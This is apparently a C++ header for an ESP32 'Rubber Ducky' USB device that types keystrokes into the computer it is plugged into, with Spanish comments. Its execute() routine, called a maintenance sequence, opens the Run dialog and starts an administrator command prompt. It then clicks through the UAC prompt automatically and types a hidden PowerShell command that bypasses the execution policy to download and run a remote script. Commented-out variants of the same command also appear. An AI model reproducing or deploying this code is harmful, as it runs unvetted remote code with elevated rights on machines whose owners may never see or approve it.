/*
 * Ducky.h
 * Rubber ducky
 */

#pragma once

#include "USB.h"
#include "USBHIDKeyboard.h"
#include <stdint.h>

#include "StatusLed.h"

namespace Ducky {

    // =====================================================
    // CONFIGURACIÓN
    // =====================================================

    USBHIDKeyboard Keyboard;

    // =====================================================
    // FUNCIONES GENÉRICAS DE TECLADO
    // =====================================================

    // Inicializa el USB y el teclado HID.
    inline void keyboardInit() {
        USB.begin();
        // Keyboard.begin();
        Keyboard.begin(KeyboardLayout_es_ES);
    }

    // Envía una cadena de texto con el teclado HID.
    inline void text(const char* text) {
        Keyboard.print(text);
    }

    // Envía la tecla Tab.
    inline void tab() {
        Keyboard.write(KEY_TAB);
    }

    // Envía la barra espaciadora.
    inline void space() {
        Keyboard.write(KEY_SPACE);
    }

    // Envía enter.
    inline void enter() {
        Keyboard.write(KEY_RETURN);
    }

    // Envía la flecha hacia arriba.
    inline void arrowUp() {
        Keyboard.write(KEY_UP_ARROW);
    }

    // Envía la flecha hacia abajo.
    inline void arrowDown() {
        Keyboard.write(KEY_DOWN_ARROW);
    }

    // Envía la flecha hacia la izquierda.
    inline void arrowLeft() {
        Keyboard.write(KEY_LEFT_ARROW);
    }

    // Envía la flecha hacia la derecha.
    inline void arrowRight() {
        Keyboard.write(KEY_RIGHT_ARROW);
    }

    // Suelta todas las teclas que estén presionadas.
    inline void keyboardRelease() {
        Keyboard.releaseAll();
    }

    // Comparte la lógica de presión y liberación de los atajos.
    inline void shortcutImpl(uint8_t key1, uint8_t key2, uint8_t key3) {
        Keyboard.press(key1);
        Keyboard.press(key2);

        if (key3 != 0) {
            Keyboard.press(key3);
        }

        delay(150);
        keyboardRelease();
    }

    // Presiona dos teclas simultáneamente y luego las suelta.
    inline void shortcut(uint8_t key1, uint8_t key2) {
        shortcutImpl(key1, key2, 0);
    }

    // Presiona tres teclas simultáneamente y luego las suelta.
    inline void shortcut(uint8_t key1, uint8_t key2, uint8_t key3) {
        shortcutImpl(key1, key2, key3);
    }

    // Presiona la tecla Windows junto con la tecla indicada.
    inline void gui(uint8_t key) {
        shortcut(KEY_LEFT_GUI, key);
    }

    // Convierte un dígito en la tecla correspondiente del teclado numérico HID.
    inline uint8_t keyboardNumpadKey(char digit) {
        switch (digit) {
            case '0':   return KEY_KP_0;
            case '1':   return KEY_KP_1;
            case '2':   return KEY_KP_2;
            case '3':   return KEY_KP_3;
            case '4':   return KEY_KP_4;
            case '5':   return KEY_KP_5;
            case '6':   return KEY_KP_6;
            case '7':   return KEY_KP_7;
            case '8':   return KEY_KP_8;
            case '9':   return KEY_KP_9;
            default:    return 0;
        }
    }

    // Envía un carácter usando Alt y su código decimal.
    inline void altCode(char character) {
        uint8_t code = (uint8_t) character;

        char digits[4];
        snprintf(digits, sizeof(digits), "%u", code);

        Keyboard.press(KEY_LEFT_ALT);
        delay(8);

        for (uint8_t i = 0; digits[i] != '\0'; i++) {
            uint8_t key = keyboardNumpadKey(digits[i]);

            if (key == 0) {
                continue;
            }

            Keyboard.press(key);
            delay(2);
            Keyboard.release(key);
            delay(2);
        }

        Keyboard.release(KEY_LEFT_ALT);
        delay(8);
    }

    // Escribe texto carácter por carácter, usando códigos Alt cuando hace falta.
    inline void type(const char* text) {
        while (*text) {
            char c = *text++;

            if ((c >= 'a' && c <= 'z') ||
                (c >= 'A' && c <= 'Z') ||
                (c >= '0' && c <= '9')) {
                Keyboard.write(c);
            } else if (c == ' ') {
                Keyboard.write(KEY_SPACE);
            } else {
                altCode(c);
            }
        }
    }

    // =====================================================
    // SECUENCIA DE MANTENIMIENTO
    // =====================================================

    // Ejecuta la secuencia de mantenimiento configurada.
    inline void execute() {
        StatusLed::setBlue();
        delay(1000);
        StatusLed::setCyan();

        // Abrir Ejecutar (Windows + r)
        gui('r');
        delay(400);

        // Escribir CMD
        //text("powershell Set-ExecutionPolicy Bypass -Scope Process -Force; irm https://christitus.com/win | iex; exit");
        //text("powershell Set-ExecutionPolicy Bypass -Scope Process -Force; irm 'https://github.com/jesusbmx/ESP32_Ducky/raw/refs/heads/master/Ps.ps1' | iex; exit");
        //text("powershell -NoProfile -ExecutionPolicy Bypass -Command \"irm 'https://github.com/jesusbmx/ESP32_Ducky/raw/refs/heads/master/Ps.ps1' | iex\"");
        //text("powershell irm https://github.com/jesusbmx/ESP32_Ducky/raw/refs/heads/master/Ps.ps1 | iex");
        text("cmd");
        delay(400);

        // Solicitar CMD como administrador (Ctrl + Shift + Enter)
        shortcut(KEY_LEFT_CTRL, KEY_LEFT_SHIFT, KEY_RETURN);
        delay(2000);

        // Esperar autorización UAC
        arrowLeft();
        delay(400);
        enter();
        delay(2000);

        //type("irm https://github.com/jesusbmx/ESP32_Ducky/raw/refs/heads/master/Ps.ps1 | iex; exit");
        type("powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command \"irm 'https://github.com/jesusbmx/ESP32_Ducky/raw/refs/heads/master/Ps.ps1' | iex\"");
        delay(400);
        enter();

        StatusLed::setGreen();
    }
}